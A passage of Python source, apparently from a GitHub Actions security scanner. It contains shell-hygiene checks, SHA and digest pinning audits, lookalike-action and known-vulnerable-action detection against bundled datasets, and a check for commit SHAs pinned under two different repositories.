        state["rows"] += 1
        out.append((("shellcheck", code), "MEDIUM", text))
        if len(out) >= _MAX_SHCHECK_ROWS_PER_RUN:
            break
    return out


def _check_shell_hygiene(docs: dict[str, dict], *, shellcheck: bool = False,
                        warnings: Optional[list[str]] = None) -> list[dict]:
    """Flag risky shell constructs in run: blocks (PW-SH-*).

    One finding per step, merging every reason: remote-code pipes, eval of
    variable/substitution content, unquoted expansion in destructive
    commands, sudo, and cd into an in-run-tainted directory. The optional
    shellcheck backend (never on by default) adds its error-level rows as
    MEDIUM reasons; a missing binary is a report warning, not a crash.
    """
    warn = warnings if warnings is not None else []
    entries: list[tuple[tuple, dict]] = []
    binary = None
    if shellcheck:
        binary = _shellcheck_binary()
        if binary is None:
            _add_warning(warn, "shellcheck backend requested but the "
                         "'shellcheck' binary was not found on PATH; "
                         "the built-in shell checks still ran")
    state = {"deadline": time.monotonic() + _SHCHECK_TOTAL_SECONDS,
             "runs": 0, "rows": 0, "runs_warned": False,
             "time_warned": False}
    for path in sorted(docs):
        doc = _as_dict(docs[path])
        workflow_env = _as_dict(doc.get("env"))
        for job_name, job_def in _iter_jobs(doc):
            job_env = {**workflow_env, **_as_dict(job_def.get("env"))}
            for idx, step in _iter_steps(job_def):
                run = _as_str(step.get("run"))
                if not run:
                    continue
                env_taint = _tainted_env({**job_env, **_as_dict(step.get("env"))})
                # Vectors PW-09 already owns for this step: the exact run
                # expressions carrying a dangerous context, and tainted env
                # var names (job-level taint is reported once per job).
                pw09_exprs = {_norm_expr(e) for e in _iter_expressions(run)
                              if _sh_expr_contexts(e)}
                reasons = _collect_shell_vectors(run, env_taint, pw09_exprs)
                if binary is not None:
                    for key, severity, text in _shellcheck_reasons(
                            run, binary, state, warn):
                        entry = reasons.get(key)
                        if entry is None:
                            if len(reasons) >= _MAX_SH_REASONS:
                                continue
                            reasons[key] = {"severity": severity,
                                            "texts": [text]}
                        else:
                            if _SEV_ORDER[severity] < _SEV_ORDER[entry["severity"]]:
                                entry["severity"] = severity
                            if text not in entry["texts"]:
                                entry["texts"].append(text)
                if not reasons:
                    continue
                label = _as_str(step.get("name")).strip() or f"step[{idx}]"
                entries.append(((path, job_name, idx),
                                _render_shell_finding(path, job_name, idx,
                                                      reasons, label)))
    entries.sort(key=lambda e: e[0])
    findings: list[dict] = []
    for i, (_key, finding) in enumerate(entries[:_MAX_SH_FINDINGS], 1):
        finding["id"] = f"PW-SH-{i:03d}"
        findings.append(finding)
    if len(entries) > _MAX_SH_FINDINGS:
        findings[-1]["evidence"] += (
            f"  (finding cap {_MAX_SH_FINDINGS} reached: "
            f"{len(entries) - _MAX_SH_FINDINGS} more not reported)")
    return findings


def _shellcheck_requested(flag: bool) -> bool:
    """--shellcheck, or PIPEWATCH_SHELLCHECK in a truthy form."""
    if flag:
        return True
    return os.environ.get("PIPEWATCH_SHELLCHECK", "").strip().lower() in (
        "1", "true", "yes", "on")


def static_analysis(repo: Path, *, shellcheck: bool = False,
                    warnings: Optional[list[str]] = None) -> list[dict]:
    """Run all static checks that don't require a baseline commit."""
    docs = _load_workflow_docs(repo)
    return (
        _check_pr_target_misuse(docs)
        + _check_script_injection(docs)
        + _check_permissions(docs)
        # The secret check dedupes itself against PW-09 per expression.
        + _check_secret_exposure(docs)
        + _check_self_hosted(docs)
        + _check_workflow_run_chains(docs)
        + _check_artifact_credential_leaks(docs)
        + _check_cache_poisoning(docs)
        # The condition check owns the if: sink; its reasons merge per
        # condition and never repeat a vector PW-09/PW-I5 already classify.
        + _check_unsound_conditions(docs)
        # The command-file check owns the $GITHUB_ENV/$GITHUB_OUTPUT/
        # $GITHUB_PATH write sink; reasons merge per write vector.
        + _check_workflow_command_injection(docs)
        # The shell check owns shell-construct risks in run:; its cd vector
        # is deduped against PW-09 expressions, and the optional shellcheck
        # backend only runs when explicitly requested.
        + _check_shell_hygiene(docs, shellcheck=shellcheck, warnings=warnings)
    )


# ── pinning audit ─────────────────────────────────────────────────────────────

@dataclass
class PinningFinding:
    path: str
    job: str
    step_index: int
    step_name: Optional[str]
    uses_ref: str
    recommendation: str


def _is_sha_pinned(ref: str) -> bool:
    _, _, pin = ref.rpartition("@")
    return bool(_SHA_RE.match(pin))


def _is_oci_digest_pinned(ref: str) -> bool:
    """docker://image@sha256:<64 hex> is an immutable OCI digest pin."""
    _, _, digest = ref.rpartition("@")
    return digest.lower().startswith("sha256:") and bool(_SHA_RE.match(digest[7:]))


def _iter_uses_refs(repo: Path):
    """Yield (path, job, step index, step name, uses ref) for every step.

    One shared walk so the pin audit and the action-intelligence checks see
    exactly the same steps, with the same safe read and bounded YAML parse.
    Job-level reusable-workflow `uses:` refs are included too, with step
    index -1 (there is no step): they are GitHub-hosted action refs and are
    just as pin-relevant as step refs. Refs are stripped here so every
    consumer keys on the same text.
    """
    for fpath in find_pipeline_files(repo):
        if fpath.suffix not in (".yml", ".yaml"):
            continue
        rel = str(fpath.relative_to(repo))
        content = _read_pipeline_file(fpath, repo)
        if content is None:
            continue
        try:
            doc = _load_yaml(content)
        except yaml.YAMLError as e:
            _record_parse_refusal(fpath, e)
            continue
        for job, job_def in _iter_jobs(doc):
            for idx, step in _iter_steps(job_def):
                if "uses" not in step:
                    continue
                ref = _as_str(step.get("uses")).strip()
                if not ref:
                    continue
                yield rel, job, idx, (_as_str(step.get("name")) or None), ref
            job_ref = _as_str(job_def.get("uses")).strip()
            if job_ref:
                yield rel, job, -1, "reusable workflow", job_ref


def audit_pinning(repo: Path) -> list[PinningFinding]:
    findings = []
    for rel, job, idx, step_name, ref in _iter_uses_refs(repo):
        if ref.startswith("./"):
            continue
        if ref.startswith("docker://"):
            # OCI image reference: a digest is the immutable pin; a
            # tag is mutable. Never suggest a GitHub-style SHA here.
            if _is_oci_digest_pinned(ref):
                continue
            image = ref[len("docker://"):].split("@")[0]
            findings.append(PinningFinding(
                rel, job, idx, step_name, ref,
                f"uses: docker://{image}@sha256:<digest>  # pin the OCI image digest",
            ))
            continue
        if "@" in ref and _is_sha_pinned(ref):
            continue
        action = ref.split("@")[0] if "@" in ref else ref
        if not _GITHUB_ACTION_RE.match(action):
            continue  # not a GitHub-hosted action ref
        tag = ref.split("@")[1] if "@" in ref else "unversioned"
        findings.append(PinningFinding(
            rel, job, idx, step_name, ref,
            f"uses: {action}@<sha>  # {tag}\n"
            f"  https://github.com/{action}/commits",
        ))
    return findings


# ── action intelligence: typosquat / known-vulnerable / archived ─────────────

# Bundled JSON datasets live beside the module in pipewatch_data/ (shipped as
# package data). They are advisory inputs, not pipeline content: each is
# size-capped, shape-validated and entry-capped before use. A stale dataset is
# only a warning; a missing/unreadable one is a coverage gap (the checks could
# not run), never a silent clean result.
_DATA_DIR = Path(__file__).resolve().parent / "pipewatch_data"
_POPULAR_ACTIONS_FILE = "popular_actions.json"
_ACTION_ADVISORIES_FILE = "action_advisories.json"
_ARCHIVED_ACTIONS_FILE = "archived_actions.json"
_MAX_DATASET_BYTES = 262_144          # 256 KiB per bundled dataset
_MAX_DATASET_ENTRIES = 500            # entries considered per dataset
_MAX_DATASET_LIST = 100              # per-entry list (compromised refs/SHAs)
_MAX_ACTION_NAME_CHARS = 120         # longer uses: names are not typosquats
_MAX_ADVISORY_RANGE_CHARS = 40       # a version bound is tiny
_DEFAULT_DATASET_MAX_AGE_DAYS = 90
_KIND_ORDER = {"vulnerable": 0, "typosquat": 1, "archived": 2, "archived-api": 3}
# Dataset keys are repositories, never subdirectory actions: matching strips
# the subdir from a uses ref, so a subdir key could never match.
_ACTION_REPO_RE = re.compile(r"^[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+$")


def _today():
    """Current UTC date. Separate function so tests can pin 'today'."""
    return datetime.now(timezone.utc).date()


def _dataset_json(filename: str) -> tuple[Optional[dict], Optional[str]]:
    """Read one bundled dataset with a hard size cap and shape validation."""
    path = _DATA_DIR / filename
    try:
        st = path.lstat()
    except OSError:
        return None, (f"action dataset '{filename}' is missing; the action "
                      "reputation checks did not run")
    if not stat.S_ISREG(st.st_mode):
        return None, (f"action dataset '{filename}' is not a regular file; "
                      "the action reputation checks did not run")
    if st.st_size > _MAX_DATASET_BYTES:
        return None, (f"action dataset '{filename}' is larger than "
                      f"{_MAX_DATASET_BYTES} bytes; refusing to load it")
    try:
        raw = path.read_text(encoding="utf-8")
    except (OSError, UnicodeDecodeError) as e:
        return None, f"action dataset '{filename}' could not be read: {e}"
    try:
        data = json.loads(raw)
    except (json.JSONDecodeError, RecursionError, ValueError):
        return None, f"action dataset '{filename}' is not valid JSON"
    if not isinstance(data, dict):
        return None, f"action dataset '{filename}' is not a JSON object"
    return data, None


def _dataset_meta(data: dict, label: str) -> list[str]:
    """Freshness warnings for one dataset (`checked` + `max_age_days`)."""
    warnings: list[str] = []
    checked_raw = data.get("checked")
    checked = None
    if isinstance(checked_raw, str):
        try:
            checked = datetime.strptime(checked_raw, "%Y-%m-%d").date()
        except ValueError:
            checked = None
    if checked is None:
        warnings.append(f"{label} has no valid 'checked' date (YYYY-MM-DD); "
                        "its freshness cannot be assessed")
    max_age = data.get("max_age_days", _DEFAULT_DATASET_MAX_AGE_DAYS)
    if (not isinstance(max_age, int) or isinstance(max_age, bool)
            or not 1 <= max_age <= 3650):
        warnings.append(f"{label} has an invalid 'max_age_days'; using "
                        f"{_DEFAULT_DATASET_MAX_AGE_DAYS}")
        max_age = _DEFAULT_DATASET_MAX_AGE_DAYS
    if checked is not None:
        age = (_today() - checked).days
        if age < 0:
            warnings.append(
                f"{label} has a future 'checked' date ({checked.isoformat()}); "
                "its freshness cannot be trusted until that is corrected")
        elif age > max_age:
            warnings.append(
                f"{label} is stale: checked {checked.isoformat()}, {age} days "
                f"old (max {max_age}). Refresh the bundled dataset from its "
                "documented sources and update 'checked'.")
    return warnings


def _load_popular_actions() -> tuple[list[str], list[str]]:
    data, err = _dataset_json(_POPULAR_ACTIONS_FILE)
    if err:
        return [], [err]
    warnings = _dataset_meta(data, "popular-actions dataset")
    actions: list[str] = []
    for item in _as_list(data.get("actions"))[:_MAX_DATASET_ENTRIES]:
        if not isinstance(item, str):
            continue
        name = item.strip()
        if 0 < len(name) <= _MAX_ACTION_NAME_CHARS and _GITHUB_ACTION_RE.match(name):
            actions.append(name)
    if not actions:
        warnings.append("popular-actions dataset has no usable entries")
    return actions, warnings


def _load_action_advisories() -> tuple[list[dict], list[str]]:
    data, err = _dataset_json(_ACTION_ADVISORIES_FILE)
    if err:
        return [], [err]
    warnings = _dataset_meta(data, "action-advisory dataset")
    advisories: list[dict] = []
    for item in _as_list(data.get("advisories"))[:_MAX_DATASET_ENTRIES]:
        if not isinstance(item, dict):
            continue
        action = _as_str(item.get("action")).strip()
        advisory_id = _as_str(item.get("id")).strip()
        if not action or not advisory_id or not _ACTION_REPO_RE.match(action):
            warnings.append("action-advisory dataset entry skipped "
                            "(missing/invalid action or id)")
            continue
        advisories.append(item)
    if not advisories:
        warnings.append("action-advisory dataset has no usable entries")
    return advisories, warnings


def _load_archived_actions() -> tuple[dict[str, dict], list[str]]:
    data, err = _dataset_json(_ARCHIVED_ACTIONS_FILE)
    if err:
        return {}, [err]
    warnings = _dataset_meta(data, "archived-actions dataset")
    archived: dict[str, dict] = {}
    for item in _as_list(data.get("actions"))[:_MAX_DATASET_ENTRIES]:
        if not isinstance(item, dict):
            warnings.append("archived-actions dataset entry skipped (not an object)")
            continue
        action = _as_str(item.get("action")).strip()
        if not action or not _ACTION_REPO_RE.match(action):
            warnings.append("archived-actions dataset entry skipped "
                            "(invalid action, expected owner/repo)")
            continue
        key = "/".join(action.lower().split("/")[:2])
        archived.setdefault(key, item)
    if not archived:
        warnings.append("archived-actions dataset has no usable entries")
    return archived, warnings


@dataclass(frozen=True)
class ActionRef:
    """One `uses:` occurrence: where it is and the full ref text."""
    path: str
    job: str
    step_index: int
    step_name: Optional[str]
    uses_ref: str
    action: str  # owner/repo[/subdir], as written


def _action_repo(action: str) -> str:
    parts = action.split("/")
    return "/".join(parts[:2]) if len(parts) >= 2 else action


def collect_action_refs(repo: Path) -> list[ActionRef]:
    """Every non-local, GitHub-hosted `uses:` ref, pinned or not."""
    out: list[ActionRef] = []
    for rel, job, idx, step_name, raw in _iter_uses_refs(repo):
        ref = raw.strip()
        if not ref or ref.startswith("./") or ref.startswith("docker://"):
            continue
        action = ref.split("@", 1)[0]
        if not _GITHUB_ACTION_RE.match(action):
            continue  # not a GitHub-hosted action ref
        out.append(ActionRef(rel, job, idx, step_name, ref, action))
    return out


@dataclass(frozen=True)
class _VersionRange:
    """A ref as a version interval: [low, high), or one exact version."""
    low: tuple[int, int, int]
    high: tuple[int, int, int]
    exact: bool


def _parse_version_range(text: str) -> Optional[_VersionRange]:
    """Parse v1 / v1.2 / v1.2.3 into a version interval.

    A partial ref (v45) can resolve to any release in its series, so it is
    represented as the whole series interval: [45.0.0, 46.0.0). An exact ref
    is a single point.
    """
    if not isinstance(text, str):
        return None
    t = text.strip()
    if not t or len(t) > _MAX_ADVISORY_RANGE_CHARS:
        return None
    if t[:1] in ("v", "V"):
        t = t[1:]
    m = re.fullmatch(r"(\d+)(?:\.(\d+))?(?:\.(\d+))?", t)
    if not m:
        return None
    major: int = int(m.group(1))
    minor: int = int(m.group(2)) if m.group(2) is not None else 0
    patch: int = int(m.group(3)) if m.group(3) is not None else 0
    low = (major, minor, patch)
    if m.group(3) is not None:
        return _VersionRange(low, low, True)
    high = (major + 1, 0, 0) if m.group(2) is None else (major, minor + 1, 0)
    return _VersionRange(low, high, False)


def _version_range_hits(candidate: _VersionRange,
                        introduced: Optional[tuple[int, int, int]],
                        fixed: Optional[tuple[int, int, int]]) -> bool:
    """Whether a ref's version interval intersects [introduced, fixed)."""
    if candidate.exact:
        return ((introduced is None or candidate.low >= introduced)
                and (fixed is None or candidate.low < fixed))
    return ((fixed is None or candidate.low < fixed)
            and (introduced is None or candidate.high > introduced))


def _ref_version_part(uses_ref: str) -> str:
    return uses_ref.rpartition("@")[2].strip() if "@" in uses_ref else ""


def _advisory_match(ref: ActionRef, advisory: dict) -> Optional[str]:
    """Why this ref matches the advisory, or None.

    Matching is by repository (subdir actions share it), then by ref:
    an exact listed compromised tag, a listed malicious commit SHA, or a
    semver-ish ref whose version interval intersects the vulnerable range.
    Branch refs and unversioned refs cannot be resolved offline and are
    skipped rather than guessed.
    """
    target = _as_str(advisory.get("action")).strip().lower()
    if not target or _action_repo(ref.action).lower() != target:
        return None
    version = _ref_version_part(ref.uses_ref)
    if not version or len(version) > _MAX_ACTION_NAME_CHARS:
        return None
    tags = [v for v in _as_list(advisory.get("vulnerable_refs"))[:_MAX_DATASET_LIST]
            if isinstance(v, str)]
    if any(version.lower() == v.strip().lower() for v in tags if v.strip()):
        return f"ref '{version}' is a listed compromised tag"
    shas = [v for v in _as_list(advisory.get("compromised_shas"))[:_MAX_DATASET_LIST]
            if isinstance(v, str)]
    if any(version.lower() == v.strip().lower() for v in shas if v.strip()):
        return f"pinned to listed malicious commit {version[:12]}…"
    candidate = _parse_version_range(version)
    if candidate is None:
        return None
    introduced = _parse_version_range(_as_str(advisory.get("introduced")))
    fixed = _parse_version_range(_as_str(advisory.get("fixed")))
    if introduced is None and fixed is None:
        return None  # tag/SHA-only advisory: no version range to match
    if _version_range_hits(candidate,
                           introduced.low if introduced else None,
                           fixed.low if fixed else None):
        span = f">= {advisory.get('introduced') or '0'}"
        if advisory.get("fixed"):
            span += f", < {advisory['fixed']}"
        return f"ref '{version}' is within the vulnerable range ({span})"
    return None


def _normalize_action_name(name: str) -> str:
    """Lowercase and drop whitespace: case is not identity, separators are.

    Hyphen/underscore/dot are kept because they change the repository name
    (`actions/check-out` is not `actions/checkout`), so a separator swap
    stays visible as an edit while `Actions/Checkout` compares equal.
    """
    return re.sub(r"\s+", "", name.lower())


def _bounded_edit_distance(a: str, b: str, max_distance: int) -> Optional[int]:
    """Levenshtein distance, or None when it exceeds max_distance.

    Banded two-row DP: any path outside the |i-j| <= max_distance band costs
    more than max_distance, so work is O(len(a) * max_distance) with
    O(len(b)) memory -- a hostile multi-KB name cannot make this quadratic.
    """
    if a == b:
        return 0
    if abs(len(a) - len(b)) > max_distance:
        return None
    if len(a) > len(b):
        a, b = b, a
    previous = list(range(len(b) + 1))
    for i, ca in enumerate(a, 1):
        current = [i]
        best = i
        lo = max(1, i - max_distance)
        hi = min(len(b), i + max_distance)
        for j in range(1, len(b) + 1):
            if j < lo or j > hi:
                current.append(max_distance + 1)
                continue
            cost = 0 if ca == b[j - 1] else 1
            value = min(previous[j] + 1, current[j - 1] + 1,
                        previous[j - 1] + cost)
            current.append(value)
            best = min(best, value)
        if best > max_distance:
            return None
        previous = current
    return previous[-1] if previous[-1] <= max_distance else None


def _typosquat_match(normalized: str,
                     popular: list[tuple[str, str]]) -> Optional[tuple[str, int]]:
    """(intended popular action, edit distance) for a lookalike, else None.

    An exact popular name is never a typosquat (even if it is also close to a
    different popular action). Threshold is 1 edit for short names and 2 for
    names of at least 10 normalized characters.
    """
    if not normalized or len(normalized) > _MAX_ACTION_NAME_CHARS:
        return None
    best: Optional[tuple[str, int]] = None
    for target, target_norm in popular:
        if normalized == target_norm:
            return None
        max_distance = 2 if min(len(normalized), len(target_norm)) >= 10 else 1
        distance = _bounded_edit_distance(normalized, target_norm, max_distance)
        if distance is not None and distance > 0:
            if best is None or distance < best[1]:
                best = (target, distance)
    return best


@dataclass
class _IntelHit:
    """One grouped finding: same rule + same subject across steps."""
    kind: str
    subject: str
    severity: str
    category: str
    refs: list[ActionRef] = field(default_factory=list)
    details: list[str] = field(default_factory=list)
    evidence: list[str] = field(default_factory=list)


@dataclass
class ActionIntel:
    findings: list[dict] = field(default_factory=list)
    warnings: list[str] = field(default_factory=list)
    flagged_refs: set[str] = field(default_factory=set)
    flagged_paths: set[str] = field(default_factory=set)
    archived_repos: set[str] = field(default_factory=set)


def _ref_pin_note(refs: list[ActionRef]) -> str:
    if not refs:
        return ""
    pinned = sum(1 for r in refs if _is_sha_pinned(r.uses_ref))
    total = len(refs)
    if pinned == total:
        return "SHA-pinned"
    if pinned == 0:
        return ("unpinned/mutable (the mutable-pin finding is folded "
                "into this one)")
    return f"{total - pinned}/{total} unpinned"


def _uses_location(path: str, job: str, step_index: int) -> str:
    """Stable location text for a step ref or a job-level reusable workflow."""
    if step_index < 0:
        return f"{path}::{job}::reusable-workflow"
    return f"{path}::{job}::step[{step_index}]"


def _render_intel_hits(hits: list[_IntelHit]) -> list[dict]:
    out = []
    for i, h in enumerate(hits, 1):
        first = h.refs[0] if h.refs else None
        location = (_uses_location(first.path, first.job, first.step_index)
                    if first else h.subject)
        files = sorted({r.path for r in h.refs})
        detail = " ".join(dict.fromkeys(h.details))
        if len(h.refs) > 1:
            detail += (f" Found in {len(h.refs)} step(s) across "
                       f"{len(files)} file(s).")
        evidence = "; ".join(dict.fromkeys(h.evidence))
        if len(files) > 1:
            shown = ", ".join(files[:5])
            if len(files) > 5:
                shown += f" … and {len(files) - 5} more"
            evidence += f"  files={shown}"
        pin_note = _ref_pin_note(h.refs)
        if pin_note:
            evidence += f"  pin={pin_note}"
        title = {
            "vulnerable": f"Known-vulnerable action: {h.subject}",
            "typosquat": f"Lookalike action name: {h.subject}",
            "archived": f"Archived action: {h.subject}",
            "archived-api": f"Archived action (GitHub API): {h.subject}",
        }.get(h.kind, h.subject)
        out.append(_finding(f"PW-ACT-{i:03d}", h.severity, h.category,
                            title, detail, location, evidence))
    return out


def _archived_api_hits(refs: list[ActionRef], token: str,
                       already_archived: set[str]) -> tuple[list[_IntelHit], list[str]]:
    """Optional, token-gated GitHub API archived-flag check.

    The network module is imported lazily here, exactly like --verify-shas, so
    pipewatch.py keeps zero network-capable imports on the default path. A
    checkout without pipewatch_verify.py degrades to a warning. API errors are
    returned as warnings, never raised: this check is additive. Repository
    grouping is case-insensitive (action owners/repos are).
    """
    try:
        from pipewatch_verify import fetch_archived_flags
    except ImportError:
        return [], ["archived check skipped: pipewatch_verify.py is not available"]
    by_repo: dict[str, tuple[str, list[ActionRef]]] = {}
    for ref in refs:
        name = _action_repo(ref.action)
        key = name.lower()
        if key not in by_repo:
            by_repo[key] = (name, [])
        by_repo[key][1].append(ref)
    candidates = [by_repo[key][0] for key in sorted(by_repo)
                  if key not in already_archived]
    flags, warnings = fetch_archived_flags(candidates, token, __version__)
    hits: list[_IntelHit] = []
    for repo_name, archived in sorted(flags.items(), key=lambda kv: kv[0].lower()):
        key = repo_name.lower()
        if not archived or key in already_archived:
            continue
        display, repo_refs = by_repo.get(key, (repo_name, []))
        h = _IntelHit("archived-api", display, "MEDIUM", "dependency-stale",
                      refs=list(repo_refs))
        h.details.append(
            f"'{display}' is archived according to the GitHub API "
            "(unmaintained, no security fixes). Migrate to a maintained action.")
        h.evidence.append(
            f"archived-repo={display}  source=GitHub API /repos/{display}")
        hits.append(h)
    return hits, warnings


def audit_action_intel(repo: Path, token: Optional[str] = None) -> ActionIntel:
    """Typosquat, known-vulnerable and archived checks over every `uses:` ref.

    Offline by default. With a token, an optional bounded GitHub API lookup
    adds the live `archived` flag for repositories the offline list does not
    already cover. Findings are grouped per (rule, ref) so one ref never
    produces the same finding twice; refs flagged here are also removed from
    the generic mutable-pin audit by the caller (the pin state is folded into
    the evidence).

    An unusable bundled dataset is a non-scored coverage-gap finding (the
    check could not run), never a silent clean result.
    """
    result = ActionIntel()
    refs = collect_action_refs(repo)
    popular, warns = _load_popular_actions()
    result.warnings.extend(warns)
    advisories, warns = _load_action_advisories()
    result.warnings.extend(warns)
    archived, warns = _load_archived_actions()
    result.warnings.extend(warns)

    gaps: list[dict] = []
    for label, usable, filename in (
        ("popular-actions", bool(popular), _POPULAR_ACTIONS_FILE),
        ("action-advisory", bool(advisories), _ACTION_ADVISORIES_FILE),
        ("archived-actions", bool(archived), _ARCHIVED_ACTIONS_FILE),
    ):
        if usable:
            continue
        gap = _finding(
            f"PW-DATA-{len(gaps)+1:03d}", "INFO", "coverage-gap",
            f"Action dataset unavailable: {label}",
            f"The bundled '{filename}' dataset could not be used, so the "
            "action reputation checks did not run for this repository. "
            "Treat this as reduced visibility, not a clean result. Reinstall "
            "pipewatch (the data ships with the package) or restore the file.",
            filename,
            "dataset unavailable",
        )
        gap["non_scored"] = True
        gaps.append(gap)

    popular_norm = [(name, norm) for name, norm in
                    ((n, _normalize_action_name(n)) for n in popular) if norm]

    hits: dict[tuple[str, str], _IntelHit] = {}

    def hit(kind: str, subject: str, severity: str, category: str,
            ref: Optional[ActionRef] = None) -> _IntelHit:
        key = (kind, subject.lower())
        h = hits.get(key)
        if h is None:
            h = _IntelHit(kind, subject, severity, category)
            hits[key] = h
        elif _SEV_ORDER.get(severity, 9) < _SEV_ORDER.get(h.severity, 9):
            h.severity = severity
        if ref is not None and ref not in h.refs:
            h.refs.append(ref)
        return h

    for ref in refs:
        action_repo = _action_repo(ref.action)
        normalized = _normalize_action_name(action_repo)
        typo = _typosquat_match(normalized, popular_norm)
        if typo:
            target, distance = typo
            h = hit("typosquat", ref.uses_ref, "HIGH", "slopsquatting", ref)
            h.details.append(
                f"'{action_repo}' is {distance} edit(s) away from the popular "
                f"action '{target}' -- this looks like a typo or an "
                "impersonation. The intended target is "
                f"'{target}'; verify the owner before using it.")
            h.evidence.append(
                f"intended={target}  distance={distance}  "
                f"normalized={normalized[:80]}")
        for advisory in advisories:
            reason = _advisory_match(ref, advisory)
            if reason is None:
                continue
            advisory_id = _as_str(advisory.get("id"))[:60]
            severity = _as_str(advisory.get("severity")).upper()
            if severity not in _SEV_ORDER:
                severity = "HIGH"
            h = hit("vulnerable", ref.uses_ref, severity,
                    "known-vulnerability", ref)
            summary = _as_str(advisory.get("summary"))[:300]
            source = _as_str(advisory.get("source"))[:200]
            h.details.append(
                f"{advisory_id}: {summary} ({reason}). Upgrade past the "
                "fixed version or pin a known-good commit.")
            h.evidence.append(
                f"advisory={advisory_id}  {reason}"
                + (f"  source={source}" if source else ""))
        entry = archived.get(action_repo.lower())
        if entry is not None:
            h = hit("archived", ref.uses_ref, "MEDIUM", "dependency-stale", ref)
            note = _as_str(entry.get("note"))[:300]
            h.details.append(
                f"'{action_repo}' is archived: it is unmaintained and will "
                f"not receive security fixes. {note}".strip())
            h.evidence.append(f"archived-repo={action_repo}  offline-list")
            result.archived_repos.add(action_repo.lower())

    if token:
        api_hits, api_warnings = _archived_api_hits(refs, token,
                                                    result.archived_repos)
        result.warnings.extend(api_warnings)
        for h in api_hits:
            key = (h.kind, h.subject.lower())
            if key in hits:
                hits[key].refs.extend(r for r in h.refs
                                      if r not in hits[key].refs)
            else:
                hits[key] = h

    ordered = sorted(hits.values(),
                     key=lambda h: (_KIND_ORDER.get(h.kind, 9),
                                    h.subject.lower()))
    result.findings = gaps + _render_intel_hits(ordered)
    result.flagged_refs = {r.uses_ref for h in ordered for r in h.refs}
    result.flagged_paths = {r.path for h in ordered for r in h.refs}
    return result


# ── ref confusion / impostor commits ─────────────────────────────────────────

# A commit SHA pinned for two different repositories is the offline signature
# of a confused or impersonated action ref. Grouping is linear in the number
# of uses: refs; these caps only bound the evidence/finding size, they are not
# needed for correctness.
_MAX_CONFUSION_GROUP_REFS = 500
_MAX_CONFUSION_FINDINGS = 100


def _pinned_sha(uses_ref: str) -> Optional[str]:
    """The full commit SHA a uses: ref is pinned to (lowercased), or None."""
    if not isinstance(uses_ref, str) or "@" not in uses_ref:
        return None
    pin = uses_ref.rpartition("@")[2].strip()
    return pin.lower() if _SHA_RE.match(pin) else None


def _ref_location(ref: ActionRef) -> str:
    return _uses_location(ref.path, ref.job, ref.step_index)


def _short_text(text: str, limit: int = _MAX_ACTION_NAME_CHARS) -> str:
    return text if len(text) <= limit else text[:limit - 1] + "…"


def audit_ref_confusion(refs: list[ActionRef]) -> list[dict]:
    """Flag one commit SHA pinned under two different repository identities.

    This is the only ref-confusion case that is provable offline: a commit
    belongs to one repository history, so ``owner/repo@<sha>`` and
    ``other/repo@<sha>`` cannot both be the action they claim to be. The
    benign explanation (a fork shares the commit object) still needs a human
    to verify the owner. Subdirectories and case variants of one repository
    are not a conflict.

    Tag/branch aliases are deliberately NOT judged here: ``@v4`` vs
    ``@v4.2.2`` is normal, and whether a renamed repository's ``@v1`` is the
    same ref needs network resolution. Only SHA identity is compared. The
    same-file sub-case (one file pinning the SHA for two different actions)
    is reported inside the same SHA finding instead of as a second finding.
    """
    by_sha: dict[str, dict[str, list[ActionRef]]] = {}
    for ref in refs:
        sha = _pinned_sha(ref.uses_ref)
        if sha is None:
            continue
        repo_id = _action_repo(ref.action).lower()
        by_sha.setdefault(sha, {}).setdefault(repo_id, []).append(ref)

    findings: list[dict] = []
    groups = [sha for sha in sorted(by_sha) if len(by_sha[sha]) >= 2]
    emitted = groups[:_MAX_CONFUSION_FINDINGS]
    dropped = len(groups) - len(emitted)
    for sha in emitted:
        repos = by_sha[sha]
        repo_counts = {rid: len(items) for rid, items in repos.items()}
        repo_text = ", ".join(
            f"{_short_text(rid)}({repo_counts[rid]})" for rid in sorted(repo_counts))
        instances = sorted(
            (r for items in repos.values() for r in items),
            key=lambda r: (r.path, r.job, r.step_index, r.uses_ref.lower()))
        truncated = len(instances) > _MAX_CONFUSION_GROUP_REFS
        instances = instances[:_MAX_CONFUSION_GROUP_REFS]

        per_file: dict[str, set[str]] = {}
        for ref in instances:
            per_file.setdefault(ref.path, set()).add(
                _action_repo(ref.action).lower())
        same_file = sorted(p for p, ids in per_file.items() if len(ids) > 1)

        unique_refs = sorted({r.uses_ref for r in instances})
        refs_text = ", ".join(_short_text(r) for r in unique_refs[:10])
        if len(unique_refs) > 10:
            refs_text += " …"
        evidence = (f"sha={sha}  repositories={repo_text}  "
                    f"instances={len(instances)}  refs={refs_text}")
        if same_file:
            evidence += f"  same-file={', '.join(same_file[:5])}"
        if truncated:
            evidence += "  (instance list truncated)"

        description = (
            f"Commit {sha[:12]}… is pinned for {len(repos)} different "
            f"repositories ({repo_text}). A commit SHA belongs to one "
            "repository history, so at least one of these pins is confused or "
            "impersonating another action -- a swapped uses: target keeping "
            "the old pin runs different code than the name suggests. A fork "
            "sharing the commit object is the benign explanation: verify the "
            "owner."
        )
        if same_file:
            description += (
                " " + ", ".join(same_file[:5])
                + " pin(s) the same SHA for more than one action in one file.")
        findings.append(_finding(
            f"PW-CONF-{len(findings)+1:03d}", "HIGH", "invalid-pin",
            f"Commit SHA shared across repositories: {sha[:12]}…",
            description, _ref_location(instances[0]), evidence,
        ))
    if dropped and findings:
        findings[-1]["evidence"] += (
            f"  (finding cap {_MAX_CONFUSION_FINDINGS} reached: "
            f"{dropped} more SHA group(s) not reported)")
    return findings


# ── runner environment ────────────────────────────────────────────────────────

@dataclass
class EnvSnapshot:
    timestamp: str
    environment: dict[str, str]
    tool_versions: dict[str, Optional[str]]
    salt: Optional[str] = None


@dataclass
class EnvDiff:
    new_vars: dict[str, str] = field(default_factory=dict)
    removed_vars: list[str] = field(default_factory=list)
    changed_vars: dict[str, tuple[str, str]] = field(default_factory=dict)
    new_tools: list[str] = field(default_factory=list)
    removed_tools: list[str] = field(default_factory=list)
    changed_tool_versions: dict[str, tuple[Optional[str], Optional[str]]] = field(default_factory=dict)
    warnings: list[str] = field(default_factory=list)

    def is_empty(self) -> bool:
        return not any([self.new_vars, self.removed_vars, self.changed_vars,
                        self.new_tools, self.removed_tools, self.changed_tool_versions,
                        self.warnings])


def _tool_version(tool: str) -> Optional[str]:
    if not shutil.which(tool):
        return None
    try:
        r = subprocess.run([tool, "--version"], capture_output=True, text=True, timeout=5)
        return (r.stdout or r.stderr or "").splitlines()[0].strip()[:120]
    except Exception:
        return "(present — version unavailable)"


